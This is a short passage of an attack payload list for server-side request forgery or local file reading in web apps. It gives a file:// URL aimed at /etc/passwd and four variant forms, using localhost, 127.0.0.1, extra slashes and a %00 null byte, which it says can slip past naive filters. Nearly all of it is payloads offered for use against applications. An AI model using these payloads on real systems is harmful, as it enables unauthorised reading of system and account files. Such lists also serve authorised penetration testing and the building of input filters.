Simple local file URL:

file:///etc/passwd

This classic payload tells the app to open the local file /etc/passwd. If the app does not block file:// URLs, it will read and return the contents of that file.

Encoded or alternate file URL forms (to bypass filters):

file://localhost/etc/passwd
file://127.0.0.1/etc/passwd
file:///etc////passwd
file:///etc/passwd%00

Sometimes apps try to block certain forms, so trying slight variations might bypass naive filters.
